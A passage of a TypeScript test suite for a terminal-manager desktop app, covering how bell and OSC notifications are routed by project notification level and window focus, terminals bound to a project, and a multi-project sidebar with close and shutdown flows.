    levelOptions(app)[1].click(); // project default → Important
    await FLUSH();
    contextMenu(projectRows(root)[1]);
    root.querySelector<HTMLButtonElement>(".chappa-row-submenu-toggle")!.click();
    expect(submenuItems(root)[0].textContent).toContain("Inherit (Important)");
    panelDispose(app);
    root.remove();
  });
});

describe("App notification levels — the event path", () => {
  it("suppresses ENTIRELY on the focused terminal of a focused window", async () => {
    const { api, notified } = stubApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => false });
    await app.mount();
    await app.newShell();
    const d = drive(app);
    expect(d.activeId).toBe(1);

    // Active + window focused: no toast AND no badge (// "a badge means something happened while you weren't looking").
    d.windowFocused = true;
    d.applyBell(bellEvent(1));
    d.applyNotify(notifyEvent(1, "", "done"));
    expect(notified).toEqual([]);
    expect(root.querySelector(".chappa-rail-bell")).toBeNull();

    // Active but the WINDOW lost focus: back to per-level behaviour.
    d.windowFocused = false;
    d.applyBell(bellEvent(1));
    expect(notified).toEqual([["shell", "Bell"]]);
    expect(root.querySelector(".chappa-rail-bell")).not.toBeNull();
    panelDispose(app);
  });

  it("still notifies a hidden terminal while the window IS focused — as a BANNER", async () => {
    const { api, notified } = stubApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => false });
    await app.mount();
    await app.newShell(); // id 1 becomes active… then hidden
    await app.newShell(); // id 2 becomes active; id 1 is hidden
    await FLUSH();
    const d = drive(app);
    d.windowFocused = true;
    d.applyBell(bellEvent(1));
    // Routing: osNotify + window FOCUSED → in-app banner, NEVER an OS
    // toast (the terminal is necessarily non-active, else suppressed).
    expect(notified).toEqual([]);
    expect(root.querySelectorAll(".chappa-banner").length).toBe(1);
    expect(root.querySelector(".chappa-banner-title")?.textContent).toBe("shell");
    expect(root.querySelectorAll(".chappa-rail-bell").length).toBe(1);
    panelDispose(app);
  });

  it("tracks the window's focus through focus/blur events", async () => {
    const { api } = stubApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => false });
    await app.mount();
    const d = drive(app);
    window.dispatchEvent(new Event("blur"));
    expect(d.windowFocused).toBe(false);
    window.dispatchEvent(new Event("focus"));
    expect(d.windowFocused).toBe(true);
    panelDispose(app);
  });

  it("attributes a titleless OSC 9 and never toasts a numeric body", async () => {
    const { api, notified } = stubApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => false });
    await app.mount();
    await app.newShell();
    await FLUSH();
    const d = drive(app);
    // Window UNFOCUSED: the OS-toast path (the focused path banners
    // instead; this test's subject is attribution + numeric spam, unchanged).
    d.windowFocused = false;

    // OSC 9 sends title "" — the terminal's display name stands in.
    d.applyNotify(notifyEvent(1, "", "build finished"));
    expect(notified).toEqual([["shell", "build finished"]]);

    // Progress spam badges but never toasts, even at level 'all'.
    notified.length = 0;
    d.applyNotify(notifyEvent(1, "", "42%"));
    expect(notified).toEqual([]);
    expect(root.querySelectorAll(".chappa-rail-bell").length).toBe(1);

    // A real title is used as sent.
    d.applyNotify(notifyEvent(1, "cargo", "done"));
    expect(notified).toEqual([["cargo", "done"]]);
    panelDispose(app);
  });

  it("badges a hidden process terminal on its CARD and clears it on activate", async () => {
    const { calls, root, app } = await openedProject();
    const rows = projectRows(root);
    // The auto-started command holds term 1; start the other so term 1 hides.
    click(rowButton(rows[1], "Start"));
    await FLUSH();
    expect(rows[1].classList.contains("active")).toBe(true);

    const d = drive(app);
    // Unfocused = the OS-toast path (focused banners instead).
    d.windowFocused = false;
    d.applyBell(bellEvent(1));
    const badge = rows[0].querySelector<HTMLElement>(".chappa-process-bell")!;
    expect(badge.style.display).toBe("inline");
    // Level 'all' also toasted, attributed to the command.
    expect(calls.osNotify).toEqual([["import + summarize on open", "Bell"]]);
    // Process entries never render as rail rows — the card is their only badge
    // surface (only the mount() shell is in the rail).
    expect(root.querySelectorAll(".chappa-rail-item").length).toBe(1);
    expect(root.querySelector(".chappa-rail-bell")).toBeNull();

    // A command notices prompts by default: its hidden output alone lights
    // nothing. Set to notice output, it lights the activity dot too.
    d.applyActivity({ event: "term://activity", term_id: 1, seq: 1 });
    const dot = rows[0].querySelector<HTMLElement>(".chappa-process-activity")!;
    expect(dot.style.display).toBe("none");
    processRowByTerm(app, 1).notify = "output";
    d.applyActivity({ event: "term://activity", term_id: 1, seq: 2 });
    expect(dot.style.display).toBe("inline-block");

    // Activating the card clears both.
    click(rows[0]);
    expect(badge.style.display).toBe("none");
    expect(dot.style.display).toBe("none");
    panelDispose(app);
    root.remove();
  });

  it("resolves a process terminal override → project default → 'all'", async () => {
    const clock = testClock();
    const { calls, root, app } = await openedProject(undefined, clock.now);
    const rows = projectRows(root);
    click(rowButton(rows[1], "Start"));
    await FLUSH();
    const d = drive(app);
    // Unfocused = the OS-toast path (focused banners instead).
    d.windowFocused = false;

    // Project default → None: the hidden command badges silently.
    app.openEditPane(1);
    levelOptions(app)[2].click();
    d.applyBell(bellEvent(1));
    expect(calls.osNotify).toEqual([]);
    expect(rows[0].querySelector<HTMLElement>(".chappa-process-bell")!.style.display).toBe("inline");

    // A per-process override of All wins over the project default.
    contextMenu(rows[0]);
    root.querySelector<HTMLButtonElement>(".chappa-row-submenu-toggle")!.click();
    submenuItems(root)[1].click(); // "All"
    clock.advance(3000); // a separate bell, not the tail of the last one
    d.applyBell(bellEvent(1));
    expect(calls.osNotify).toEqual([["import + summarize on open", "Bell"]]);

    // Important filters bells back out, but not OSC notifies.
    contextMenu(rows[0]);
    root.querySelector<HTMLButtonElement>(".chappa-row-submenu-toggle")!.click();
    submenuItems(root)[2].click(); // "Important"
    calls.osNotify.length = 0;
    clock.advance(3000);
    d.applyBell(bellEvent(1));
    expect(calls.osNotify).toEqual([]);
    // Right after the bell: one event, and the text still toasts (the bell
    // did not).
    d.applyNotify(notifyEvent(1, "", "tests failed"));
    expect(calls.osNotify).toEqual([["import + summarize on open", "tests failed"]]);
    panelDispose(app);
    root.remove();
  });

  it("a PLAIN SHELL resolves to the active project's default (chappa-ai decision)", async () => {
    // Project-less terminals resolve to the open project's default, so
    // silencing a project silences the shell sitting next to it.
    const clock = testClock();
    const { calls, root, app } = await openedProject(
      { projects: [{ id: 1, name: "chappa-ai", path: "/p/chappa-ai", icon: null, notificationLevel: "none" }] },
      clock.now,
    );
    const d = drive(app);
    // Unfocused = the OS-toast path (focused banners instead).
    d.windowFocused = false;
    // The mount() shell (id 900 from the project stub) is hidden behind the
    // auto-started command's panel.
    expect(d.activeId).not.toBe(900);
    d.applyBell(bellEvent(900));
    expect(calls.osNotify).toEqual([]);
    expect(root.querySelector(".chappa-rail-bell")).not.toBeNull();

    // Raise the project default to All: the same shell now toasts.
    app.openEditPane(1);
    levelOptions(app)[0].click();
    clock.advance(3000);
    d.applyBell(bellEvent(900));
    expect(calls.osNotify).toEqual([["shell", "Bell"]]);
    panelDispose(app);
    root.remove();
  });
});

// --- project terminals ---------------------------------------------

const TERM_PROFILES = [
  { name: "Windows PowerShell", command: "powershell.exe -NoLogo", enabled: true },
  { name: "Git Bash", command: "bash.exe", enabled: false },
];

/** One non-auto command, so the subsection has COMMANDS rows to sit above
 *  without any spawn of its own racing the terminal ids. */
const TERM_COMMAND: ipc.ProjectProcessDto = {
  name: "chappa-ai tui",
  command: "py app/tui.py",
  status: "stopped",
  autoStart: false,
  autoRestart: false,
  restartWhenChanged: [],
  termId: null,
  exitCode: null,
  notificationLevel: null,
  workingDir: null,
  env: {},
  favorite: false,
  disableAutoRename: false,
};

/**
 * An opened project whose spawn stub hands out DISTINCT terminal ids and
 * records each spec. Two departures from `projectApi`, both forced:
 *  - its `createTerminal` answers 900 for every spawn, which would collapse
 *    the mount shell and every project terminal onto one entry;
 *  - its `openProject` answers every id with projects[0], so a two-project
 *    fixture would hand project 2 project 1's notification default — exactly
 *    the distinction the boundary case turns on.
 * The mount shell is term 700; project terminals follow at 701, 702, …
 */
async function projectTerminals(
  opts: {
    projects?: ipc.ProjectInfoDto[];
    confirm?: (name: string) => Promise<boolean>;
  } = {},
) {
  const projects = opts.projects ?? [
    { id: 1, name: "chappa-ai", path: "/p/chappa-ai", icon: null, notificationLevel: null },
  ];
  const { api, calls } = projectApi({ projects });
  api.openProject = vi.fn(async (id: number) => {
    calls.openProject.push(id);
    return {
      project: projects.find((p) => p.id === id)!,
      trustPending: false,
      trustPrompt: null,
      trustHash: "h",
      processes: [TERM_COMMAND],
    };
  });
  const spawns: Array<{ cwd?: string; profile?: string }> = [];
  let nextTerm = 700;
  api.createTerminal = vi.fn(async (o: ipc.CreateTerminalOptions) => {
    spawns.push({ cwd: o.spec.cwd, profile: o.spec.profile });
    return nextTerm++;
  });
  const root = document.createElement("div");
  document.body.appendChild(root);
  const app = new App({
    root,
    api,
    settings: stubSettings({ shellProfiles: TERM_PROFILES }).store,
    confirm: opts.confirm ?? (async () => false),
    confirmProjectTrust: async () => false,
  });
  await app.mount();
  await app.newShell(); // blank start: the workspace shell (700)
  await app.openProject(projects[0].id);
  await FLUSH();
  return { api, calls, spawns, root, app };
}

const termAdd = (root: HTMLElement): HTMLButtonElement =>
  root.querySelector<HTMLButtonElement>(".chappa-project-term-add")!;

const termRows = (root: HTMLElement): NodeListOf<Element> =>
  root.querySelectorAll(".chappa-project-term-row");

describe("App project terminals", () => {
  it("puts a TERMINALS subsection with a right count and the ＋ ON the header line", async () => {
    const { root, app } = await projectTerminals();
    const terms = root.querySelector<HTMLElement>(".chappa-project-terms")!;
    expect(terms.closest(".chappa-project-section")).not.toBeNull();
    expect(terms.querySelector(".chappa-subsection-label")?.textContent).toBe("TERMINALS");
    expect(terms.querySelector(".chappa-subsection-count")?.textContent).toBe("0");

    // "the add affordance ON the header line — a small `+` (and the profile
    // `▾` if cheap, same menu as the rail's) at the right of the TERMINALS
    // header."
    const header = terms.querySelector<HTMLElement>(".chappa-subsection-header")!;
    expect(termAdd(root).closest(".chappa-subsection-header")).toBe(header);
    expect(root.querySelector(".chappa-project-term-more")!.closest(".chappa-subsection-header")).toBe(
      header,
    );
    // Deliberate (2026-08-15): the add affordances ride the
    // header line, NOT a separate '+ Add terminal' row.
    expect(
      [...root.querySelectorAll("button")].some((b) => /add terminal/i.test(b.textContent ?? "")),
    ).toBe(false);

    // "between the header/picker and the COMMANDS rows". The notification
    // picker moved into the Edit pane, so the TERMINALS subsection
    // now sits directly under the header, before COMMANDS.
    const kids = [...root.querySelector(".chappa-project-section")!.children];
    expect(kids[0].className).toBe("chappa-project-header");
    expect(kids.indexOf(terms)).toBeLessThan(
      kids.indexOf(root.querySelector(".chappa-project-processes")!),
    );
    panelDispose(app);
    root.remove();
  });

  it("the ＋ spawns the default shell with cwd = the project root", async () => {
    const { root, app, spawns } = await projectTerminals();
    click(termAdd(root));
    await FLUSH();
    // "`+` spawns the default shell (profile menu: that profile) with
    // `cwd = project root`."
    expect(spawns[spawns.length - 1]).toEqual({ cwd: "/p/chappa-ai", profile: undefined });
    expect(termRows(root).length).toBe(1);
    expect(root.querySelector(".chappa-subsection-count")?.textContent).toBe("1");
    panelDispose(app);
    root.remove();
  });

  it("the ▾ offers the same profile list and spawns it with the same cwd", async () => {
    const { root, app, spawns } = await projectTerminals();
    click(root.querySelector<HTMLButtonElement>(".chappa-project-term-more")!);
    const options = [...root.querySelectorAll<HTMLButtonElement>(".chappa-project-term-option")];
    expect(options.map((o) => o.textContent)).toEqual(["Default shell", "Windows PowerShell"]);
    // The rail's own menu is untouched: its selectors match only its options.
    expect(root.querySelectorAll(".chappa-new-term-option").length).toBe(0);
    options[1].click();
    await FLUSH();
    expect(spawns[spawns.length - 1]).toEqual({ cwd: "/p/chappa-ai", profile: "Windows PowerShell" });
    expect(termRows(root).length).toBe(1);
    panelDispose(app);
    root.remove();
  });

  it("renders the bound terminal as a rail-anatomy row with badges", async () => {
    const { calls, root, app } = await projectTerminals();
    click(termAdd(root));
    await FLUSH();
    let row = termRows(root)[0];
    expect(row.querySelector(".chappa-status-dot")).not.toBeNull();
    expect(row.querySelector(".chappa-rail-name")?.textContent).toBe("shell");
    expect(row.querySelector(".chappa-rail-close")).not.toBeNull();

    // Hide it behind the workspace shell (the real path: click its rail row).
    click(root.querySelector(".chappa-rail-list .chappa-rail-item")!);
    const d = drive(app);
    // Unfocused = the OS-toast path (focused banners instead).
    d.windowFocused = false;
    d.applyActivity({ event: "term://activity", term_id: 701, seq: 1 });
    d.applyBell(bellEvent(701));
    row = termRows(root)[0];
    expect(row.querySelector(".chappa-rail-activity")).not.toBeNull();
    expect(row.querySelector(".chappa-rail-bell")).not.toBeNull();
    // The badges land on the SUBSECTION row, never on a workspace rail row.
    expect(root.querySelector(".chappa-rail-list .chappa-rail-bell")).toBeNull();
    // Level 'all' (no project default) also toasts, attributed to the shell.
    expect(calls.osNotify).toEqual([["shell", "Bell"]]);

    // Activating clears both — the rail's "shown until activate" rule.
    click(termRows(root)[0]);
    row = termRows(root)[0];
    expect(row.querySelector(".chappa-rail-activity")).toBeNull();
    expect(row.querySelector(".chappa-rail-bell")).toBeNull();
    panelDispose(app);
    root.remove();
  });

  it("a bound terminal resolves ITS OWNING project's level, not the active one", async () => {
    // Boundary: two projects, the terminal bound to the NON-active one.
    // "Notification resolution for a bound terminal = ITS project's default
    // (then 'all'), regardless of which project is active."
    const { calls, root, app } = await projectTerminals({
      projects: [
        { id: 1, name: "quiet", path: "/p/quiet", icon: null, notificationLevel: "none" },
        { id: 2, name: "loud", path: "/p/loud", icon: null, notificationLevel: null },
      ],
    });
    click(termAdd(root));
    await FLUSH();
    expect(termRows(root).length).toBe(1);

    // Switch to project 2 (level 'all'): the section hides project 1's row…
    await app.openProject(2);
    await FLUSH();
    expect(termRows(root).length).toBe(0);
    expect(root.querySelector(".chappa-subsection-count")?.textContent).toBe("0");

    // …but the terminal is alive and still resolves project 1 → 'none'.
    const d = drive(app);
    d.windowFocused = false; // nothing is suppressed by the focused rule
    d.applyBell(bellEvent(701));
    expect(calls.osNotify).toEqual([]);
    // Control, same event one line later: the PLAIN workspace shell keeps the
    // behaviour — the ACTIVE project (2 → 'all') — and toasts. Only
    // the binding differs between the two entries.
    d.applyBell(bellEvent(700));
    expect(calls.osNotify).toEqual([["shell", "Bell"]]);

    // The badge it earned while hidden is there until it is looked at…
    const entries = (app as unknown as { entries: Map<number, RailEntry> }).entries;
    expect(entries.get(701)!.bell).toBe(true);
    // …and "re-opening shows them again": switching back fronts the project's
    // remembered pane, this terminal, and being shown clears the badge.
    await app.openProject(1);
    await FLUSH();
    const rows = termRows(root);
    expect(rows.length).toBe(1);
    expect((app as unknown as { activeId: number | null }).activeId).toBe(701);
    expect(entries.get(701)!.bell).toBe(false);
    panelDispose(app);
    root.remove();
  });

  it("× runs the normal confirm-when-running close flow", async () => {
    const confirmed: string[] = [];
    const { api, root, app } = await projectTerminals({
      confirm: async (name) => {
        confirmed.push(name);
        return true;
      },
    });
    click(termAdd(root));
    await FLUSH();
    termRows(root)[0].querySelector<HTMLButtonElement>(".chappa-rail-close")!.click();
    // A starting/running terminal asks first (synchronously; only the ANSWER
    // is async).
    expect(confirmed).toEqual(["shell"]);
    await FLUSH();
    expect(termRows(root).length).toBe(0);
    expect(root.querySelector(".chappa-subsection-count")?.textContent).toBe("0");
    expect(api.closeTerminal).toHaveBeenCalledWith(701);
    panelDispose(app);
    root.remove();
  });

  it("keeps project terminals OUT of the workspace rail and its count", async () => {
    const { root, app } = await projectTerminals();
    click(termAdd(root));
    await FLUSH();
    click(termAdd(root));
    await FLUSH();
    expect(termRows(root).length).toBe(2);
    expect(root.querySelector(".chappa-subsection-count")?.textContent).toBe("2");
    // The rail still holds only the mount() shell.
    expect(root.querySelectorAll(".chappa-rail-list .chappa-rail-item").length).toBe(1);
    expect(root.querySelector(".chappa-rail-header-label")?.textContent).toBe("TERMINALS");
    expect(root.querySelector(".chappa-rail-header .chappa-subsection-count")?.textContent).toBe("1");
    panelDispose(app);
    root.remove();
  });

  it("skips rebuilding the bound-terminal rows when nothing visible changed", async () => {
    const { root, app } = await projectTerminals();
    click(termAdd(root)); // bound terminal → 701, active
    await FLUSH();
    // Park activation on the workspace shell so the bound row is a bystander.
    click(root.querySelector<HTMLButtonElement>(".chappa-rail-list .chappa-rail-item")!);
    const row = termRows(root)[0];

    // A rail repaint with nothing visibly different keeps the SAME row node
    // (the signature guard): renderRail tails into the subsection on every
    // event, and most events change nothing a bound-terminal row shows.
    (app as unknown as { renderRail: () => void }).renderRail();
    expect(termRows(root)[0]).toBe(row);

    // A visible change (bell badge on the hidden bound terminal) rebuilds.
    const d = drive(app);
    d.windowFocused = true;
    d.applyBell(bellEvent(701));
    const rebuilt = termRows(root)[0];
    expect(rebuilt).not.toBe(row);
    expect(rebuilt.querySelector(".chappa-rail-bell")).not.toBeNull();
    panelDispose(app);
    root.remove();
  });
});

// --- multi-project rail --------------------------------------------

/** Both projects define the SAME process names — the boundary fixture: a
 *  name collision between their processes must still drive status/badges to
 *  the right rows. `server` auto-starts; `chappa-ai tui` never does. */
const COLLIDING_PROCESSES: ipc.ProjectProcessDto[] = [
  {
    name: "server",
    command: "py app/server.py",
    status: "stopped",
    autoStart: true,
    autoRestart: false,
    restartWhenChanged: [],
    termId: null,
    exitCode: null,
    notificationLevel: null,
    workingDir: null,
    env: {},
    favorite: false,
    disableAutoRename: false,
  },
  {
    name: "chappa-ai tui",
    command: "py app/tui.py",
    status: "stopped",
    autoStart: false,
    autoRestart: false,
    restartWhenChanged: [],
    termId: null,
    exitCode: null,
    notificationLevel: null,
    workingDir: null,
    env: {},
    favorite: false,
    disableAutoRename: false,
  },
];

/**
 * Two stored projects whose `openProject` answers each id with ITS OWN row
 * (the shared `projectApi` stub answers projects[0] for every id — exactly
 * the distinction a two-project fixture turns on). Process panels get
 * distinct term ids from `startProjectProcess` (1, 2, …); the mount shell is
 * 900 from the base stub.
 */
async function multiProject(opts: {
  projects?: ipc.ProjectInfoDto[];
  processes?: ipc.ProjectProcessDto[];
  confirmProjectClose?: (name: string, running: string[]) => Promise<boolean>;
  settings?: AppOptions["settings"];
  now?: () => number;
} = {}) {
  const projects = opts.projects ?? [
    { id: 1, name: "chappa-ai", path: "/p/chappa-ai", icon: null, notificationLevel: null },
    { id: 2, name: "health", path: "/p/health", icon: null, notificationLevel: null },
  ];
  const { api, calls } = projectApi({ projects });
  api.openProject = vi.fn(async (id: number) => {
    calls.openProject.push(id);
    return {
      project: projects.find((p) => p.id === id)!,
      trustPending: false,
      trustPrompt: null,
      trustHash: "h",
      processes: opts.processes ?? COLLIDING_PROCESSES,
    };
  });
  const root = document.createElement("div");
  document.body.appendChild(root);
  const app = new App({
    root,
    api,
    confirm: async () => false,
    confirmProjectTrust: async () => false,
    confirmProjectClose: opts.confirmProjectClose,
    ...(opts.settings ? { settings: opts.settings } : {}),
    ...(opts.now ? { now: opts.now } : {}),
  });
  await app.mount();
  await app.newShell(); // blank start: the mount shell (900)
  return { api, calls, root, app };
}

const summaries = (root: HTMLElement): NodeListOf<HTMLElement> =>
  root.querySelectorAll<HTMLElement>(".chappa-project-summary");

describe("App multi-project rail", () => {
  it("routes status, badges and lifecycle by (project, name) across a name collision", async () => {
    // Every open project keeps its row here: the test reads an idle row's
    // count and its bell in place.
    const { calls, root, app } = await multiProject({ settings: stubSettings({ sidebarHideIdleProjects: false }).store });
    await app.openProject(1); // auto-starts chappa-ai's `server` → term 1
    await FLUSH();
    await app.openProject(2); // auto-starts health's `server` → term 2
    await FLUSH();
    expect(calls.startProcess).toEqual([
      [1, "server"],
      [2, "server"],
    ]);
    const appAny = app as unknown as {
      applyProcessStatus: (p: ipc.ProjectProcessStatusEvent) => void;
    };

    // Health is expanded; its `server` row is the visible one.
    const visible = projectRows(root)[0];
    appAny.applyProcessStatus({ project_id: 2, name: "server", status: "running", exit_code: null, term_id: 2 });
    expect(visible.querySelector(".chappa-status-pill")?.textContent).toBe("running");

    // ChappaAi's SAME-NAME process exits: health's visible row must not move; the
    // summary row's running count follows chappa-ai's own rows.
    appAny.applyProcessStatus({ project_id: 1, name: "server", status: "exited", exit_code: 0, term_id: 1 });
    expect(visible.querySelector(".chappa-status-pill")?.textContent).toBe("running");
    const summary = summaries(root)[0];
    expect(summary.querySelector(".chappa-project-summary-name")?.textContent).toBe("chappa-ai");
    expect(summary.querySelector(".chappa-project-pill")?.textContent).toBe("0/2");

    // A bell on chappa-ai's hidden `server` terminal (term 1) badges CHAPPA: the
    // aggregated summary bell lights and the toast attributes chappa-ai's process;
    // health's visible same-name card stays clean.
    const d = drive(app);
    // Unfocused = the OS-toast path (focused banners instead).
    d.windowFocused = false;
    d.applyBell(bellEvent(1));
    expect(calls.osNotify).toEqual([["server", "Bell"]]);
    expect(summary.querySelector<HTMLElement>(".chappa-rail-bell")!.style.display).toBe("inline");
    expect(visible.querySelector<HTMLElement>(".chappa-process-bell")!.style.display).toBe("none");

    // Expand chappa-ai (click its summary): NO IPC re-open — the Rust open_project
    // resets the runtime, so an already-open id must expand from cache.
    click(summary);
    expect(calls.openProject).toEqual([1, 2]);
    // Its row shows the status it earned in the background…
    const chappaAiRow = projectRows(root)[0];
    expect(chappaAiRow.querySelector(".chappa-status-pill")?.textContent).toBe("exited");
    // …and the switch fronted chappa-ai's remembered pane, its `server`
    // terminal: being shown is activation, which clears the CARD badge (the
    // rule). Health (now the summary) shows no aggregated badge of its own.
    expect((app as unknown as { activeId: number | null }).activeId).toBe(1);
    expect(chappaAiRow.querySelector<HTMLElement>(".chappa-process-bell")!.style.display).toBe("none");
    expect(summaries(root)[0].querySelector(".chappa-project-summary-name")?.textContent).toBe("health");
    expect(summaries(root)[0].querySelector<HTMLElement>(".chappa-rail-bell")!.style.display).toBe("none");
    panelDispose(app);
    root.remove();
  });

  it("the aggregated summary badge clears on expand, and nothing restarts", async () => {
    const { calls, root, app } = await multiProject();
    await app.openProject(1);
    await FLUSH();
    await app.openProject(2);
    await FLUSH();
    const d = drive(app);
    d.windowFocused = true;
    d.applyBell(bellEvent(1)); // chappa-ai's background `server`
    const summary = summaries(root)[0];
    expect(summary.querySelector<HTMLElement>(".chappa-rail-bell")!.style.display).toBe("inline");

    const startsBefore = calls.startProcess.length;
    click(summary); // expand chappa-ai
    // Expanding cleared the AGGREGATED badge: collapse chappa-ai again (expand
    // health) and its summary comes back clean.
    click(summaries(root)[0]); // health's summary → expand health
    const chappaAiSummary = summaries(root)[0];
    expect(chappaAiSummary.querySelector(".chappa-project-summary-name")?.textContent).toBe("chappa-ai");
    expect(chappaAiSummary.querySelector<HTMLElement>(".chappa-rail-bell")!.style.display).toBe("none");
    // Switching back and forth started/stopped NOTHING.
    expect(calls.startProcess.length).toBe(startsBefore);
    expect(calls.stopProcess).toEqual([]);
    panelDispose(app);
    root.remove();
  });

  it("plain workspace shells re-resolve to the newly EXPANDED project's default", async () => {
    const clock = testClock();
    const { calls, root, app } = await multiProject({
      now: clock.now,
      projects: [
        { id: 1, name: "quiet", path: "/p/quiet", icon: null, notificationLevel: "none" },
        { id: 2, name: "loud", path: "/p/loud", icon: null, notificationLevel: null },
      ],
      processes: [],
    });
    await app.openProject(1);
    await FLUSH();
    await app.openProject(2);
    await FLUSH();
    const d = drive(app);
    d.windowFocused = false; // the focused-terminal rule stays out of the way

    // Expanded = loud (null → 'all'): the mount shell (term 900) toasts.
    d.applyBell(bellEvent(900));
    expect(calls.osNotify).toEqual([["shell", "Bell"]]);

    // Expand quiet — an already-open id, so NO IPC — and the same shell now
    // resolves 'none': badge only.
    await app.openProject(1);
    expect(calls.openProject).toEqual([1, 2]);
    clock.advance(3000);
    d.applyBell(bellEvent(900));
    expect(calls.osNotify).toEqual([["shell", "Bell"]]);
    panelDispose(app);
    root.remove();
  });

  it("explicit close confirms with the running list, stops, and tears down", async () => {
    const asked: Array<[string, string[]]> = [];
    const { calls, root, app } = await multiProject({
      confirmProjectClose: async (name, running) => {
        asked.push([name, running]);
        return true;
      },
    });
    await app.openProject(1); // auto-starts `server`
    await FLUSH();

    // The switcher menu's per-row × is the affordance for the EXPANDED
    // project.
    click(root.querySelector<HTMLButtonElement>(".chappa-project-switcher")!);
    const closeBtn = root.querySelector<HTMLButtonElement>(".chappa-project-close")!;
    expect(closeBtn.title).toContain('Close project "chappa-ai"');
    click(closeBtn);
    await FLUSH();

    expect(asked).toEqual([["chappa-ai", ["server"]]]);
    expect(calls.stopProcess).toEqual([[1, "server"]]);
    // The project is gone: section hidden, switcher reset, no summary row.
    expect(root.querySelector<HTMLElement>(".chappa-project-section")!.style.display).toBe("none");
    expect(root.querySelector(".chappa-project-switcher")?.textContent).toBe("Project…");
    expect(summaries(root).length).toBe(0);
    panelDispose(app);
    root.remove();
  });

  it("a refused close-project confirm stops nothing and keeps the project open", async () => {
    const { calls, root, app } = await multiProject({
      confirmProjectClose: async () => false,
    });
    await app.openProject(1);
    await FLUSH();
    await app.closeProjectFlow(1);
    expect(calls.stopProcess).toEqual([]);
    expect(root.querySelector<HTMLElement>(".chappa-project-section")!.style.display).toBe("block");
    panelDispose(app);
    root.remove();
  });

  it("skips the close confirm entirely when nothing is running", async () => {
    const asked: string[] = [];
    const { calls, root, app } = await multiProject({
      processes: [{ ...COLLIDING_PROCESSES[1] }], // only the never-started command
      confirmProjectClose: async (name) => {
        asked.push(name);
        return true;
      },
    });
    await app.openProject(1);
    await FLUSH();
    await app.closeProjectFlow(1);
    expect(asked).toEqual([]); // never asked
    expect(calls.stopProcess).toEqual([]);
    expect(root.querySelector<HTMLElement>(".chappa-project-section")!.style.display).toBe("none");
    panelDispose(app);
    root.remove();
  });

  it("closing a BACKGROUND project from its summary × leaves the expanded one alone", async () => {
    const asked: Array<[string, string[]]> = [];
    const { calls, root, app } = await multiProject({
      confirmProjectClose: async (name, running) => {
        asked.push([name, running]);
        return true;
      },
    });
    await app.openProject(1);
    await FLUSH();
    await app.openProject(2);
    await FLUSH();

    click(summaries(root)[0].querySelector<HTMLButtonElement>(".chappa-project-summary-close")!);
    await FLUSH();
    expect(asked).toEqual([["chappa-ai", ["server"]]]);
    expect(calls.stopProcess).toEqual([[1, "server"]]);
    // Health stays expanded and untouched.
    expect(summaries(root).length).toBe(0);
    expect(root.querySelector(".chappa-project-switcher")?.textContent).toBe("health");
    expect(projectRows(root).length).toBe(2);
    panelDispose(app);
    root.remove();
  });

  it("explicit close also closes the project's bound terminals (listed in the confirm)", async () => {
    const asked: Array<[string, string[]]> = [];
    const { api, root, app } = await projectTerminals();
    (app as unknown as { confirmProjectClose: (n: string, r: string[]) => Promise<boolean> }).confirmProjectClose =
      async (name: string, running: string[]) => {
        asked.push([name, running]);
        return true;
      };
    click(termAdd(root)); // bound terminal → term 701
    await FLUSH();
    await app.closeProjectFlow(1);
    await FLUSH();
    // The live bound terminal was named in the confirm and closed with the
    // project ("Project terminals of a closed project close too").
    expect(asked).toEqual([["chappa-ai", ["shell"]]]);
    expect(api.closeTerminal).toHaveBeenCalledWith(701);
    expect(termRows(root).length).toBe(0);
    panelDispose(app);
    root.remove();
  });

  it("closing the EXPANDED project expands the most recent remaining one", async () => {
    // Decided behaviour: the one-expanded invariant
    // holds whenever any project remains open.
    const { root, app } = await multiProject({
      confirmProjectClose: async () => true,
    });
    await app.openProject(1);
    await FLUSH();
    await app.openProject(2);
    await FLUSH();
    await app.closeProjectFlow(2); // the expanded one
    await FLUSH();
    expect(root.querySelector(".chappa-project-switcher")?.textContent).toBe("chappa-ai");
    expect(root.querySelector<HTMLElement>(".chappa-project-section")!.style.display).toBe("block");
    expect(summaries(root).length).toBe(0);
    panelDispose(app);
    root.remove();
  });

  it("app shutdown stops EVERY open project's processes, not just the expanded one", async () => {
    const { calls, app, root } = await multiProject();
    await app.openProject(1); // `server` → term 1
    await FLUSH();
    await app.openProject(2); // `server` → term 2
    await FLUSH();
    app.closeAll();
    const stops = calls.stopProcess.map(([id, name]) => `${id}:${name}`).sort();
    expect(stops).toEqual(["1:server", "2:server"]);
    root.remove();
  });

  it("project panels of a collapsed project stay alive in the stack (hidden)", async () => {
    const { root, app } = await multiProject();
    await app.openProject(1);
    await FLUSH();
    await app.openProject(2);
    await FLUSH();
    // chappa-ai's `server` panel (term 1) is still an entry with a host in the
    // stack, hidden behind health's active panel.
    const entries = (app as unknown as { entries: Map<number, RailEntry> }).entries;
    expect(entries.has(1)).toBe(true);
    expect(entries.get(1)!.host.isConnected).toBe(true);
    expect(entries.get(1)!.host.classList.contains("active")).toBe(false);
    panelDispose(app);
    root.remove();
  });

  it("summary rows are a DIV with the expand button and × as SIBLINGS (valid HTML)", async () => {
    // The row used to be a <button> with the × nested inside it — invalid
    // HTML (renderProjectMenu's own rule). Now: div > [expand | ×].
    const { root, app } = await multiProject();
    await app.openProject(1);
    await FLUSH();
    await app.openProject(2);
    await FLUSH();
    const summary = summaries(root)[0];
    expect(summary.tagName).not.toBe("BUTTON");
    const expand = summary.querySelector<HTMLButtonElement>(".chappa-project-summary-expand")!;
    const closeBtn = summary.querySelector<HTMLButtonElement>(".chappa-project-summary-close")!;
    expect(expand.tagName).toBe("BUTTON");
    expect(closeBtn.tagName).toBe("BUTTON");
    // Siblings, never nested: each button's closest button is itself.
    expect(expand.parentElement).toBe(summary);
    expect(closeBtn.parentElement).toBe(summary);
    expect(closeBtn.closest("button")).toBe(closeBtn);
    // The expand button's click (what Enter/Space synthesize) expands: it
    // bubbles to the row's delegated handler.
    click(expand);
    expect(root.querySelector(".chappa-project-switcher")?.textContent).toBe("chappa-ai");
    panelDispose(app);
    root.remove();
  });

  it("re-expanding keeps the ACTIVE accent on the still-active process card", async () => {
    const { root, app } = await multiProject();
    await app.openProject(1); // chappa-ai's server → term 1
    await FLUSH();
    await app.openProject(2); // health's server → term 2, now active
    await FLUSH();

